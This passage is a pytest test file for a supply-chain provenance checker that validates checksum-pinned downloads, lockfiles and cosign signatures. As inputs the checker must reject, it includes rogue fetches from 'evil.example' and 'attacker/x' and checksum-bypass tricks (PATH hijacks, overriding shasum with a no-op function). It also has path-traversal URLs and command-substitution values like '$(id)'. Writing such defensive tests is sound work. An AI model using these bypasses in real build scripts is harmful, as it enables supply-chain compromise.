SHELL_CHECK = 'echo "$SUM  out" | shasum -a 256 -c -'


@pytest.mark.parametrize(
    ("change", "error"),
    [
        ((SHELL_CHECK, "sha256sum out"), "s.sh: the fetched file out is not checked against $SUM on the next line"),
        (
            (SHELL_CHECK, "sha256sum -c --ignore-missing other.sha256 # out"),
            "s.sh: the fetched file out is not checked against $SUM on the next line",
        ),
        (
            (SHELL_CHECK, "echo $SUM out; shasum --version"),
            "s.sh: the fetched file out is not checked against $SUM on the next line",
        ),
        (
            (SHELL_CHECK, f"{SHELL_CHECK} # out"),
            "s.sh: the fetched file out is not checked against $SUM on the next line",
        ),
        ((f'$NAME"\n{SHELL_CHECK}', f'$NAME" # x\n{SHELL_CHECK}'), "s.sh: cannot read this fetch"),
        ((SHELL_CHECK, f"{SHELL_CHECK}\ncp evil out"), f"s.sh: {verify_provenance.UNREAD_LINE}: cp evil out"),
        (
            (SHELL_CHECK, f"{SHELL_CHECK}\ngh release download -R attacker/x -p out --clobber"),
            f"s.sh: {verify_provenance.UNREAD_LINE}: gh release download",
        ),
        ((SHELL_CHECK, f"{SHELL_CHECK}\ncat evil > out"), f"s.sh: {verify_provenance.UNREAD_LINE}: cat evil > out"),
        (("set -eu\n", "set -eu\nset +e\n"), f"s.sh: {verify_provenance.UNREAD_LINE}: set +e"),
        (("set -eu\n", ""), "s.sh: needs a top-level set -e before the fetch"),
        (("set -eu\n", "set -eu\nshasum() { :; }\n"), f"s.sh: {verify_provenance.UNREAD_LINE}: shasum() {{ :; }}"),
        (("set -eu\n", "set -eu\ncat > /dev/null <<EOF\n"), f"s.sh: {verify_provenance.UNREAD_LINE}: cat > /dev/null"),
        ((SHELL_CHECK, f"{SHELL_CHECK}\nSUM=0"), "s.sh: $SUM is used outside its definition and checksum lines"),
        (
            (SHELL_CHECK, f"{SHELL_CHECK}\nshasum -a 256 -c sums.txt"),
            "s.sh: cannot read this checksum line: shasum -a 256 -c sums.txt",
        ),
        (('"$PINS" | cut', '"$PINS" "$PINS" | cut'), "s.sh: needs one top-level SUM="),
        (
            (SHELL_CHECK, 'echo "$SUM  out" | sha256sum -c -'),
            "s.sh: the fetched file out is not checked against $SUM on the next line",
        ),
        (
            ("/adapters/agentgateway", "/elsewhere"),
            "s.sh: claims no *.sha256 file: it names elsewhere/agentgateway-v1.8.1",
        ),
    ],
)
def test_a_shell_fetch_without_its_one_checksum_check_is_an_error(change, error):
    assert SHELL.count(change[0]) == 1
    downloads, errors = verify_provenance.shell_downloads("s.sh", SHELL.replace(*change), gateway_sums(), set())
    assert downloads == set()
    assert any(found.startswith(error) for found in errors), errors


def test_a_cached_gateway_check_with_sha256sum_is_an_error():
    script = (ROOT / FETCH_GATEWAY).read_text()
    cached = '"$SUM  $CACHE/$NAME" | shasum -a 256 -c -'
    assert script.count(cached) == 1
    changed = script.replace(cached, '"$SUM  $CACHE/$NAME" | sha256sum -c -')
    downloads, errors = verify_provenance.shell_downloads(FETCH_GATEWAY, changed, gateway_sums(), set())
    assert downloads == set()
    assert (
        f'{FETCH_GATEWAY}: cannot read this checksum line: if echo "$SUM  $CACHE/$NAME" | sha256sum -c - >/dev/null'
        " 2>&1; then"
    ) in errors, errors


GATEWAY_CHECK = 'echo "$SUM  $download" | shasum -a 256 -c - >/dev/null\n'


@pytest.mark.parametrize(
    ("change", "line"),
    [
        (("VERSION=v1.8.1\n", "VERSION=v1.8.1\nPATH=/tmp/fake:$PATH\n"), "PATH=/tmp/fake:$PATH"),
        (("VERSION=v1.8.1\n", "VERSION=v1.8.1\nhash -p /tmp/fake/shasum shasum\n"), "hash -p /tmp/fake/shasum shasum"),
        (
            ("VERSION=v1.8.1\n", 'VERSION=v1.8.1\n. "$(dirname "$0")/override.sh"\n'),
            '. "$(dirname "$0")/override.sh"',
        ),
        ((GATEWAY_CHECK, f"{GATEWAY_CHECK}download=/tmp/evil\n"), "download=/tmp/evil"),
        ((GATEWAY_CHECK, f'{GATEWAY_CHECK}. "$(dirname "$0")/override.sh"\n'), '. "$(dirname "$0")/override.sh"'),
        ((GATEWAY_CHECK, f'{GATEWAY_CHECK}/bin/cp /tmp/e "$download"\n'), '/bin/cp /tmp/e "$download"'),
        ((GATEWAY_CHECK, f'{GATEWAY_CHECK}cp /tmp/e "$download"\n'), 'cp /tmp/e "$download"'),
    ],
)
def test_a_line_in_the_gateway_fetch_script_outside_the_read_forms_is_an_error(change, line):
    script = (ROOT / FETCH_GATEWAY).read_text()
    assert script.count(change[0]) == 1
    downloads, errors = verify_provenance.shell_downloads(FETCH_GATEWAY, script.replace(*change), gateway_sums(), set())
    assert downloads == set()
    assert f"{FETCH_GATEWAY}: {verify_provenance.UNREAD_LINE}: {line}" in errors, errors


@pytest.mark.parametrize(
    ("text", "error"),
    [
        (SHELL.replace("VERSION=v1.8.1\n", ""), "s.sh: $VERSION in the fetch URL is unset"),
        (SHELL.replace("agentgateway/releases", "$OWNER/releases"), "s.sh: $OWNER in the fetch URL is unset"),
        (SHELL + 'curl -o two "https://example.com/v1/x"\n', "s.sh: needs exactly one fetch command"),
        (SHELL.replace("curl", "wget"), "s.sh: cannot read this fetch"),
        (SHELL.replace("agentgateway-$VERSION.sha256", "pins.sha256"), "s.sh: claims no *.sha256 file"),
        (SHELL + "wget -O bin https://evil.example/bin\n", "s.sh: needs exactly one fetch command"),
        (
            "V=v1.8.1\nPINS=agentgateway-$V.sha256\n"
            "curl -fsSLo /dev/null https://github.com/agentgateway/agentgateway/releases/download/$V/agentgateway-linux-amd64\n"
            "wget -O bin https://evil.example/bin\nsha256sum -c agentgateway-$V.sha256\n",
            "s.sh: needs exactly one fetch command",
        ),
        (
            "VERSION=v1.0\nPINS=agentgateway-v1.8.1.sha256\ncurl $URL # https://good.example/releases/v1.0/tool\n"
            f"echo {ARBITRARY} | {CHECK}\n",
            "s.sh: cannot read this fetch",
        ),
        (SHELL.replace("curl -o out", "curl -o other"), "s.sh: the fetched file other is not checked"),
        (SHELL.replace('"$SUM  out"', '"$SUM  outside"'), "s.sh: the fetched file out is not checked"),
        (SHELL + "# https://github.com/agentgateway/agentgateway/releases/download/v1.8.1/x\n", "s.sh: an https URL"),
        (SHELL.replace("curl -o out", "curl --output=out -K cfg"), "s.sh: cannot read this fetch"),
    ],
)
def test_a_shell_download_that_cannot_be_reconstructed_is_an_error(text, error):
    claimed = set()
    downloads, errors = verify_provenance.shell_downloads("s.sh", text, gateway_sums(), claimed)
    assert downloads == set()
    assert any(found.startswith(error) for found in errors), errors


def test_a_malformed_checksum_line_is_an_error():
    sums = {GATEWAY_SUMS: [f"{NODE} agentgateway-linux-amd64"]}
    _, errors = verify_provenance.shell_downloads("s.sh", SHELL, sums, set())
    assert errors[0] == f"{GATEWAY_SUMS}: cannot read checksum line: {NODE} agentgateway-linux-amd64"


SHELL_TRAVERSAL = "$NAME/../../../../../../../attacker/evil/releases/download/v1.8.1/agentgateway-linux-amd64"


def climbing_gateway(tail):
    text = (ROOT / FETCH_GATEWAY).read_text()
    url = f"https://{GATEWAY_RELEASES}/$VERSION/$NAME"
    assert text.count(url) == 1
    return verify_provenance.shell_downloads(
        FETCH_GATEWAY, text.replace(url, url.replace("$NAME", tail)), gateway_sums(), set()
    )


def test_a_gateway_fetch_url_that_climbs_after_an_expanded_name_is_an_error():
    downloads, errors = climbing_gateway(SHELL_TRAVERSAL)
    assert downloads == set()
    assert errors == [f"{FETCH_GATEWAY}: the fetch URL must end in $NAME, the file its digest line looks up"]


def test_a_gateway_fetch_url_that_climbs_and_ends_in_the_name_is_an_error():
    downloads, errors = climbing_gateway(SHELL_TRAVERSAL.replace("agentgateway-linux-amd64", "$NAME"))
    assert downloads == set()
    climbing = [error for error in errors if error.endswith(verify_provenance.BAD_SEGMENT)]
    assert len(climbing) == 9, errors
    assert all("/../" in error for error in climbing)


@pytest.mark.parametrize(
    ("tail", "error"),
    [
        ("$NAME/$TAIL", "s.sh: $TAIL in the fetch URL is unset"),
        ("$ARCH/../../../../../attacker/evil/releases/download/v9.9/tool", "s.sh: $ARCH in the fetch URL is unset"),
        ("${ARCH}/../../../../../attacker/evil/releases/download/v9.9/tool", "s.sh: $ARCH in the fetch URL is unset"),
        ("$ASSET", "s.sh: $ASSET in the fetch URL is unset"),
        ("${NAME:-x}", "s.sh: cannot resolve every part of"),
        ("$(id)", "s.sh: cannot resolve every part of"),
        ("$1", "s.sh: cannot resolve every part of"),
        ("`id`", "s.sh: cannot resolve every part of"),
        ("$NAMEx", "s.sh: $NAMEx in the fetch URL is unset"),
        ("sub/$NAME", "must end in its version segment and one file name"),
    ],
)
def test_a_shell_fetch_url_with_an_unresolved_part_or_a_path_after_its_version_is_an_error(tail, error):
    text = SHELL.replace(SHELL_URL, SHELL_URL.replace("$NAME", tail))
    downloads, errors = verify_provenance.shell_downloads("s.sh", text, gateway_sums(), set())
    assert downloads == set()
    assert any(error in found for found in errors), errors


@pytest.mark.parametrize(
    ("change", "variable"),
    [
        (("VERSION=v1.8.1\n", "VERSION=v1.8.1\nVERSION=$(cat version)\n"), "VERSION"),
        (("VERSION=v1.8.1\n", "VERSION=v1.8.1\nread VERSION\n"), "VERSION"),
        (("VERSION=v1.8.1\n", "export VERSION=v1.8.1\n"), "VERSION"),
        (("VERSION=v1.8.1\n", "if false; then\nVERSION=v1.8.1\nfi\n"), "VERSION"),
        (("VERSION=v1.8.1\n", "VERSION=v1.8.1\nVERSION=v1.8.2\n"), "VERSION"),
        (("NAME=agentgateway-$PLATFORM\n", ""), "NAME"),
        (("NAME=agentgateway-$PLATFORM\n", "for NAME in a b; do :; done\n"), "NAME"),
        (("\texit 1\n", ""), "PLATFORM"),
        (("*)\n", "*) ;;\nx)\n"), "PLATFORM"),
        (("Linux-aarch64) PLATFORM=linux-arm64 ;;\n", "Linux-aarch64) PLATFORM=$(cat p) ;;\n"), "PLATFORM"),
        (("esac\n", "esac\ncase x in\ny) PLATFORM=linux-arm64 ;;\n*) exit 1 ;;\nesac\n"), "PLATFORM"),
    ],
)
def test_a_shell_fetch_url_variable_that_may_be_unset_or_set_another_way_is_an_error(change, variable):
    text = SHELL.replace(*change)
    assert text != SHELL
    downloads, errors = verify_provenance.shell_downloads("s.sh", text, gateway_sums(), set())
    assert downloads == set()
    assert errors == [f"s.sh: ${variable} in the fetch URL is unset, or set in a way this check cannot read"]


def test_a_shell_variable_set_after_the_fetch_is_an_error():
    text = SHELL.replace("VERSION=v1.8.1\n", "").replace("shasum -a 256 -c -\n", "shasum -a 256 -c -\nVERSION=v1.8.1\n")
    _, errors = verify_provenance.shell_downloads("s.sh", text, gateway_sums(), set())
    assert errors == ["s.sh: $VERSION in the fetch URL is unset, or set in a way this check cannot read"]


@pytest.mark.parametrize(
    ("change", "error"),
    [
        (("curl -o out", "if true; then\ncurl -o out"), "s.sh: cannot read its if, case and loop nesting"),
        (("curl -o out", "fi\ncurl -o out"), "s.sh: cannot read its if, case and loop nesting"),
        (("curl -o out", "f() {\ncurl -o out"), "s.sh: cannot read its if, case and loop nesting"),
    ],
)
def test_a_shell_fetch_whose_nesting_cannot_be_read_is_an_error(change, error):
    _, errors = verify_provenance.shell_downloads("s.sh", SHELL.replace(*change), gateway_sums(), set())
    assert errors == [error]


def test_a_shell_fetch_inside_a_block_is_an_error():
    text = SHELL.replace("curl -o out", "if true; then\ncurl -o out").replace("-c -\n", "-c -\nfi\n")
    _, errors = verify_provenance.shell_downloads("s.sh", text, gateway_sums(), set())
    assert errors == ["s.sh: the fetch must not be inside an if, case, loop or function"]


def test_a_checksum_line_the_shell_fetch_never_downloads_is_an_error():
    text = SHELL.replace("Linux-aarch64) PLATFORM=linux-arm64 ;;\n", "")
    downloads, errors = verify_provenance.shell_downloads("s.sh", text, gateway_sums(), set())
    assert len(downloads) == 2
    assert errors == [f"{GATEWAY_SUMS}: agentgateway-linux-arm64: s.sh never fetches this file"]


def test_a_shell_fetch_of_a_file_without_a_checksum_line_is_an_error():
    sums = {GATEWAY_SUMS: gateway_sums()[GATEWAY_SUMS][:2]}
    downloads, errors = verify_provenance.shell_downloads("s.sh", SHELL, sums, set())
    assert len(downloads) == 2
    assert len(errors) == 1 and errors[0].endswith("no claimed checksum file has a line for agentgateway-linux-arm64")


def test_the_gateway_fetch_script_downloads_carry_the_exact_fetched_urls():
    downloads, _ = verify_provenance.shell_downloads(
        FETCH_GATEWAY, (ROOT / FETCH_GATEWAY).read_text(), gateway_sums(), set()
    )
    assert {download.url for download in downloads} == {
        f"https://{GATEWAY_RELEASES}/v1.8.1/agentgateway-{platform}"
        for platform in ("darwin-arm64", "linux-amd64", "linux-arm64")
    }


LOCK = "examples/live-run/package-lock.json"


def test_the_live_run_lock_gives_one_npm_download_per_package():
    downloads, errors = verify_provenance.lock_downloads(LOCK, (ROOT / LOCK).read_text())
    assert errors == []
    assert {download.pin.name for download in downloads} == CLAUDE_PACKAGES
    assert all(download.pin.kind == "npm" and download.url.startswith("https://") for download in downloads)
    main = next(download for download in downloads if download.pin.name == "@anthropic-ai/claude-code")
    assert str(main) == f"@anthropic-ai/claude-code@{main.pin.tag}"


@pytest.mark.parametrize(
    ("text", "error"),
    [
        ('{"lockfileVersion": 1, "packages": {}}', "lock.json: lockfileVersion must be 2 or 3"),
        ('{"lockfileVersion": 3, "packages": []}', "lock.json: packages must be an object"),
        ("{", "lock.json: is not JSON:"),
        (
            '{"lockfileVersion": 3, "packages": {"node_modules/a": {"version": "1", "resolved": "https://r/a.tgz"}}}',
            "lock.json: node_modules/a: needs version, integrity and an https resolved",
        ),
        (
            '{"lockfileVersion": 3, "packages": {"node_modules/a": {"version": "1", "integrity": "sha512-x",'
            ' "resolved": "http://r/a.tgz"}}}',
            "lock.json: node_modules/a: needs version, integrity and an https resolved",
        ),
    ],
)
def test_a_lock_entry_without_a_pinned_https_tarball_is_an_error(text, error):
    downloads, errors = verify_provenance.lock_downloads("lock.json", text)
    assert downloads == set()
    assert len(errors) == 1 and errors[0].startswith(error), errors


def test_the_marker_pattern_runs_under_git_grep_and_finds_every_site_form(tmp_path):
    assert not verify_provenance.MARKER_PATTERN.startswith("-")
    repo = tmp_path / "markers"
    repo.mkdir()
    git(repo, "init", "--quiet")
    commit(
        repo,
        {
            "Dockerfile": f"ADD --checksum=sha256:{NODE} {KUBECTL} /k\n",
            ".github/workflows/w.yml": "run: sha256sum -c sums\n",
            "fetch.sh": "shasum -a 256 -c -\n",
            "package-lock.json": '{"integrity": "sha512-x"}\n',
            "upper.sh": "SHA256SUM -c -\n",
            "mixed.sh": "Sha256Sum -c -\n",
            "Containerfile": f"ADD --CHECKSUM=sha256:{NODE} {KUBECTL} /k\n",
            "spaced.json": '{"Integrity"  : "x"}\n',
            "yarn.lock": f"  integrity sha512-{SRI_BODY}\n",
            "go.sum": f"example.com/x v1.0.0 h1:{'A' * 43}=\n",
            "Cargo.lock": 'checksum = "abc"\n',
            "poetry.lock": f'{{file = "x.whl", hash = "sha256:{NODE}"}}\n',
            "Pipfile.lock": '"hashes": [\n',
            "tools.sh": "openssl \t dgst -sha256 x\n",
        },
    )
    lines = verify_pins.grep(repo, "HEAD", verify_provenance.MARKER_PATTERN, ".", deadline=later())
    assert {path for path, _ in lines} == {
        "Dockerfile",
        ".github/workflows/w.yml",
        "fetch.sh",
        "package-lock.json",
        "upper.sh",
        "mixed.sh",
        "Containerfile",
        "spaced.json",
        "yarn.lock",
        "go.sum",
        "Cargo.lock",
        "poetry.lock",
        "Pipfile.lock",
        "tools.sh",
    }


def test_a_checksum_marker_outside_a_known_site_is_an_error_and_only_listed_paths_are_skipped(tmp_path):
    repo = tmp_path / "scope"
    repo.mkdir()
    git(repo, "init", "--quiet")
    commit(
        repo,
        {
            "tool.py": "subprocess.run(['sha256sum', path])\n",
            "agent_bailiff/snapshot.py": 'PREFIX_SHA256 = "x"\n',
            "README.md": "run sha256sum -c\n",
            "scripts/verify_provenance.py": "MARKER = 'sha256sum'\n",
            "tests/test_x.py": "sha256sum\n",
            "tests/new_fixture.yaml": "sha256sum\n",
            **dict.fromkeys(verify_provenance.FIXTURES, "sha256sum\n"),
            **dict.fromkeys(verify_provenance.VENDORED_FILE_CHECKS, "python3 -c 'import hashlib'\n"),
            "orphan.sha256": f"{NODE}  thing\n",
        },
    )
    found, errors = verify_provenance.downloads_at(repo, "HEAD", later())
    assert found == Counter()
    assert errors == [
        "tests/new_fixture.yaml: has a checksum marker this check cannot read",
        "tests/test_x.py: has a checksum marker this check cannot read",
        "tool.py: has a checksum marker this check cannot read",
        "orphan.sha256: no shell site claims this checksum file",
    ]


OTHER_HASH = "cannot read a download pinned with this hash form"
OTHER_HASH_FORMS = [
    f"echo '{NODE}  x' | sha512sum -c",
    f"echo '{NODE}  x' | sha384sum -c",
    "b2sum -c x.b2",
    "openssl dgst -sha256 x",
    f"pip download --hash=sha256:{NODE} x",
    "sha1sum -c x.sha1",
    "md5sum -c x.md5",
    "sha224sum -c x.sha224",
    "cksum x",
    "openssl sha256 x",
    "openssl  dgst -sha256 x",
    "openssl\tdgst -sha256 x",
    f"pip install --hash sha256:{NODE} x",
    'python3 -c \'import hashlib; print(hashlib.sha256(open("x", "rb").read()).hexdigest())\'',
    "SHA1SUM -c x.sha1",
    "Md5Sum -c x.md5",
    "OPENSSL DGST -sha256 x",
    "PYTHON3 -c 'import HashLib'",
]
OTHER_LOCK_FORMS = [
    ("yarn.lock", f"  integrity sha512-{SRI_BODY}\n"),
    ("pnpm-lock.yaml", f"    resolution: {{integrity: sha512-{SRI_BODY}}}\n"),
    ("yarn.lock", "  integrity sha512-abc\n"),
    ("pnpm-lock.yaml", "    integrity: sha512-abc\n"),
    ("bun.lock", "    Integrity:  SHA512-abc\n"),
    ("go.sum", f"example.com/x v1.0.0 h1:{'A' * 43}=\n"),
    ("Cargo.lock", 'checksum = "abc"\n'),
    ("poetry.lock", f'{{file = "x.whl", hash = "sha256:{NODE}"}}\n'),
    ("Pipfile.lock", '"hashes": [\n'),
    ("uv.lock.bak", f'{{ url = "https://x/x.whl", hash = "sha256:{NODE}" }}\n'),
]


def scope_repository(tmp_path, files):
    repo = tmp_path / "scope"
    repo.mkdir()
    git(repo, "init", "--quiet")
    commit(repo, files)
    return verify_provenance.downloads_at(repo, "HEAD", later())


@pytest.mark.parametrize("form", OTHER_HASH_FORMS)
@pytest.mark.parametrize(
    ("path", "text", "line"),
    [
        ("Dockerfile", "FROM scratch\nRUN {form}\n", "RUN {form}"),
        (".github/workflows/w.yml", WORKFLOW + "          {form}\n", "{form}"),
        ("fetch.sh", "{form}\n", "{form}"),
        ("tools/requirements.txt", "{form}\n", "{form}"),
    ],
)
def test_a_download_pinned_with_another_hash_form_is_an_error(tmp_path, form, path, text, line):
    _, errors = scope_repository(tmp_path, {path: text.replace("{form}", form)})
    assert f"{path}: {OTHER_HASH}: {line.replace('{form}', form)}" in errors, errors


def test_an_uppercase_digest_in_a_workflow_is_an_unpaired_value(tmp_path):
    path = ".github/workflows/u.yml"
    _, errors = scope_repository(tmp_path, {path: f"jobs:\n  a:\n    steps:\n      - run: echo {ARBITRARY.upper()}\n"})
    assert errors == [f"{path}: {ARBITRARY.upper()} is not a paired _SHA256 value"]


def test_only_the_listed_lockfiles_are_out_of_scope(tmp_path):
    pip = f"requests==2.32.5 \\\n    --hash=sha256:{NODE}\n"
    uv = f'wheels = [{{ url = "https://x/x.whl", hash = "sha256:{NODE}" }}]\n'
    files = {path: uv if path.endswith(".lock") else pip for path in verify_provenance.LOCKFILES}
    assert "uv.lock" in files
    assert scope_repository(tmp_path, files) == (Counter(), [])


@pytest.mark.parametrize("path", ["requirements-dev.txt", "deploy/requirements-ci.txt", "requirements-ci.txt.bak"])
def test_a_pip_hash_lock_at_any_other_path_is_an_error(tmp_path, path):
    _, errors = scope_repository(tmp_path, {path: f"x==1 --hash=sha256:{NODE}\n"})
    assert f"{path}: {OTHER_HASH}: x==1 --hash=sha256:{NODE}" in errors, errors


@pytest.mark.parametrize(("name", "text"), OTHER_LOCK_FORMS)
@pytest.mark.parametrize("directory", ["", "tools/"])
def test_a_lockfile_integrity_form_at_any_path_is_an_error(tmp_path, name, text, directory):
    path = directory + name
    _, errors = scope_repository(tmp_path, {path: text})
    assert f"{path}: {OTHER_HASH}: {text.strip()}" in errors, errors


@pytest.mark.parametrize(
    ("path", "text"),
    [
        ("fetch.sh", "python3 -c 'import hashlib'\n"),
        ("Dockerfile", "FROM scratch\nRUN python3 -c 'import hashlib'\n"),
        (".github/workflows/w.yml", "jobs:\n  a:\n    steps:\n      - run: python3 -c 'import hashlib'\n"),
        ("tests/fetch.sh", "python3 -c 'import HASHLIB'\n"),
    ],
)
def test_a_hashlib_check_outside_python_source_is_an_error(tmp_path, path, text):
    _, errors = scope_repository(tmp_path, {path: text})
    line = text.splitlines()[-1].strip().removeprefix("- run: ")
    assert any(error.startswith(f"{path}: {OTHER_HASH}: ") and line in error for error in errors), errors


def test_hashlib_in_python_source_without_a_checksum_tool_is_not_a_site(tmp_path):
    assert scope_repository(tmp_path, {"agent_bailiff/digest.py": "import hashlib\n"}) == (Counter(), [])


def test_every_download_pinned_in_the_repository_is_found_with_a_policy_entry():
    found, errors = verify_provenance.downloads_at(ROOT, "HEAD", later())
    assert errors == []
    assert Counter(path for path, _ in found.elements()) == {
        "examples/live-run/Dockerfile": 4,
        FETCH_GATEWAY: 3,
        ".github/workflows/image-scan.yml": 1,
        ".github/workflows/pins.yml": 1,
        LOCK: 9,
    }
    assert verify_provenance.coverage_errors(found, verify_provenance.base_policy()) == []


KUBECTL_ADD = f"ADD --checksum=sha256:{{digest}} --chmod=0755 \\\n    {KUBECTL} /tools/amd64/kubectl\n"


@pytest.fixture
def kubectl(repository, trusted):
    policy = POLICY_TEXT + SIGNED_BLOB
    trusted.write_text(policy)
    commit(repository, {verify_provenance.POLICY: policy, "tools/Dockerfile": KUBECTL_ADD.format(digest=NODE)})
    return repository


def test_a_checksum_pinned_add_rewritten_as_a_plain_add_fails_as_a_dropped_signed_pin(kubectl, cosign):
    commit(kubectl, {"tools/Dockerfile": f"ADD {KUBECTL} /tools/amd64/kubectl\n"})
    assert pull_request(kubectl) == [
        "blob dl.k8s.io/release: signed pin no longer found at head; a signed pin cannot be removed or hidden in a"
        " pull request; owner bypass"
    ]
    assert cosign.calls() == []


def test_a_new_unsigned_npm_upstream_only_in_head_needs_a_policy_first_pull_request(repository, cosign):
    lock = (
        '{"lockfileVersion": 3, "packages": {"": {}, "node_modules/left-pad": {"version": "1.3.0",'
        ' "integrity": "sha512-x", "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz"}}}\n'
    )
    commit(
        repository,
        {verify_provenance.POLICY: POLICY_TEXT + 'npm = ["left-pad"]\n', "web/package-lock.json": lock},
    )
    assert pull_request(repository) == ["left-pad@1.3.0: no entry in the base signer policy"]
    assert cosign.calls() == []


def test_all_names_downloads_without_an_entry(repository, cosign):
    commit(repository, {"tools/Dockerfile": KUBECTL_ADD.format(digest=NODE)})
    assert verify_provenance.verify(repository, "all", None, 0) == [
        f"tools/Dockerfile: {KUBECTL} sha256:{NODE}: no entry in {verify_provenance.POLICY}"
    ]


KUBECTL_BYTES = b"kubectl binary"
KUBECTL_SHA = hashlib.sha256(KUBECTL_BYTES).hexdigest()


class Response:
    def __init__(self, body, url, headers=None, delay=0.0, size=4, served=None):
        self.chunks = [body[index : index + size] for index in range(0, len(body), size)]
        self.url = url
        self.headers = headers or {}
        self.delay = delay
        self.served = served

    def __enter__(self):
        if self.served:
            self.served.enter()
        return self

    def __exit__(self, *exc):
        if self.served:
            self.served.leave()
        return False

    def read1(self, size):
        time.sleep(self.delay)
        if not self.chunks and self.served and self.served.cut:
            raise self.served.cut
        return self.chunks.pop(0) if self.chunks else b""


class Served:
    def __init__(self):
        self.lock = threading.Lock()
        self.active = 0
        self.peak = 0
        self.requested = []
        self.routes = {}
        self.cut = None

    def enter(self):
        with self.lock:
            self.active += 1
            self.peak = max(self.peak, self.active)

    def leave(self):
        with self.lock:
            self.active -= 1

    def route(self, url, body, **options):
        self.routes[url] = lambda: Response(body, options.pop("final", url), **options)

    def open(self, url, timeout):
        assert timeout > 0
        self.requested.append(url)
        return self.routes[url]()


@pytest.fixture
def served(monkeypatch, tmp_path):
    served = Served()
    for suffix, body in ((".sig", b"sig"), (".cert", b"cert"), (".sigstore.json", b"{}")):
        served.route(KUBECTL + suffix, body)
    served.route(KUBECTL, KUBECTL_BYTES)
    monkeypatch.setattr(verify_provenance, "urlopen", served.open)
    temporary = tmp_path / "temporary"
    temporary.mkdir()
    monkeypatch.setattr(tempfile, "tempdir", str(temporary))
    served.temporary = temporary
    return served


def artifact_argv(call):
    *flags, separator, artifact = call
    assert separator == "--"
    assert Path(artifact).name == "artifact"
    files = ("--signature=", "--certificate=", "--bundle=")
    return [
        flag.split("=")[0] + "=" + Path(flag.split("=")[1]).name if flag.startswith(files) else flag for flag in flags
    ]


@pytest.mark.parametrize(
    ("scheme", "signature", "fetched"),
    [
        ("sig-cert", ["--signature=signature", "--certificate=certificate"], [".sig", ".cert"]),
        ("bundle", ["--bundle=bundle"], [".sigstore.json"]),
    ],
)
def test_a_changed_signed_download_is_fetched_checked_and_verified(
    kubectl, cosign, served, trusted, scheme, signature, fetched
):
    policy = POLICY_TEXT + SIGNED_BLOB.replace("sig-cert", scheme)
    trusted.write_text(policy)
    commit(kubectl, {verify_provenance.POLICY: policy, "tools/Dockerfile": KUBECTL_ADD.format(digest=KUBECTL_SHA)})
    assert pull_request(kubectl) == []
    assert served.requested == [KUBECTL, *(KUBECTL + suffix for suffix in fetched)]
    [call] = cosign.argv()
    assert artifact_argv(call) == [
        "verify-blob",
        "--certificate-identity=krel-staging@x.example",
        f"--certificate-oidc-issuer={GOOGLE}",
        *signature,
    ]
    assert list(served.temporary.iterdir()) == []


def test_a_signed_download_with_a_traversal_url_is_never_fetched(kubectl, cosign, served):
    climbing = KUBECTL.replace("/bin/", "/../../../evil/release/v9.9/bin/")
    served.route(climbing, b"evil")
    commit(kubectl, {"tools/Dockerfile": KUBECTL_ADD.replace(KUBECTL, climbing).format(digest=KUBECTL_SHA)})
    assert pull_request(kubectl) == [
        f"tools/Dockerfile: {climbing}: {verify_provenance.BAD_SEGMENT}",
        "blob dl.k8s.io/release: signed pin no longer found at head; a signed pin cannot be removed or hidden in a"
        " pull request; owner bypass",
    ]
    assert served.requested == []
    assert cosign.calls() == []


def test_a_downloaded_sha256_that_differs_from_the_pin_fails_without_cosign(kubectl, cosign, served):
    commit(kubectl, {"tools/Dockerfile": KUBECTL_ADD.format(digest=ARBITRARY)})
    assert pull_request(kubectl) == [
        f"{KUBECTL} sha256:{ARBITRARY}: downloaded sha256 {KUBECTL_SHA}, pinned {ARBITRARY}"
    ]
    assert served.requested == [KUBECTL]
    assert cosign.calls() == []
    assert list(served.temporary.iterdir()) == []


def test_a_download_that_fails_signature_verification_names_the_identity(kubectl, cosign, served):
    cosign.install({"verify-blob": 12}, stderr="none of the expected identities matched")
    commit(kubectl, {"tools/Dockerfile": KUBECTL_ADD.format(digest=KUBECTL_SHA)})
    assert pull_request(kubectl) == [
        f"{KUBECTL} sha256:{KUBECTL_SHA}: no signature by krel-staging@x.example ({GOOGLE}): cosign exit 12:"
        " none of the expected identities matched"
    ]
    assert list(served.temporary.iterdir()) == []


@pytest.mark.parametrize(
    ("length", "reason"),
    [("14", "Content-Length 14 is over the 4 byte cap"), ("+1", "Content-Length '+1' is not a byte count")],
)
def test_a_content_length_over_the_cap_or_unreadable_fails_before_reading(
    kubectl, cosign, served, monkeypatch, length, reason
):
    monkeypatch.setattr(verify_provenance, "DOWNLOAD_CAPS", {"dl.k8s.io/release": 4})
    served.route(KUBECTL, b"", headers={"Content-Length": length})
    commit(kubectl, {"tools/Dockerfile": KUBECTL_ADD.format(digest=KUBECTL_SHA)})
    assert pull_request(kubectl) == [f"{KUBECTL}: {reason}"]
    assert list(served.temporary.iterdir()) == []


def test_a_stream_over_the_cap_stops(kubectl, cosign, served, monkeypatch):
    monkeypatch.setattr(verify_provenance, "DOWNLOAD_CAPS", {"dl.k8s.io/release": 8})
    commit(kubectl, {"tools/Dockerfile": KUBECTL_ADD.format(digest=KUBECTL_SHA)})
    assert pull_request(kubectl) == [f"{KUBECTL}: is over the 8 byte cap"]
    assert cosign.calls() == []
    assert list(served.temporary.iterdir()) == []


MEASURED_LARGEST_ASSET = {
    "dl.k8s.io/release": 61_890_722,
    "github.com/aquasecurity/trivy/releases/download": 52_714_130,
    "github.com/sigstore/cosign/releases/download": 147_143_814,
}


def test_each_signed_download_upstream_is_capped_near_twice_its_largest_measured_asset():
    signed = {
        name
        for (kind, name), entry in verify_provenance.base_policy().items()
        if kind == "blob" and isinstance(entry, Signed)
    }
    assert set(verify_provenance.DOWNLOAD_CAPS) == signed == set(MEASURED_LARGEST_ASSET)
    for name, size in MEASURED_LARGEST_ASSET.items():
        assert 2 * size <= verify_provenance.DOWNLOAD_CAPS[name] <= 2 * size + 10_000_000


def test_concurrent_downloads_use_at_most_two_of_the_largest_caps_on_disk():
    largest = (
        max(verify_provenance.DOWNLOAD_CAPS.values())
        + len(verify_provenance.SIGNATURE_FILES["sig-cert"]) * verify_provenance.MAX_BLOB_BYTES
    )
    assert verify_provenance.DOWNLOAD_WORKERS * largest <= 605_000_000


def test_a_signed_download_from_an_upstream_with_no_cap_fails_before_fetching(kubectl, cosign, served, monkeypatch):
    monkeypatch.setattr(verify_provenance, "DOWNLOAD_CAPS", {})
    commit(kubectl, {"tools/Dockerfile": KUBECTL_ADD.format(digest=KUBECTL_SHA)})
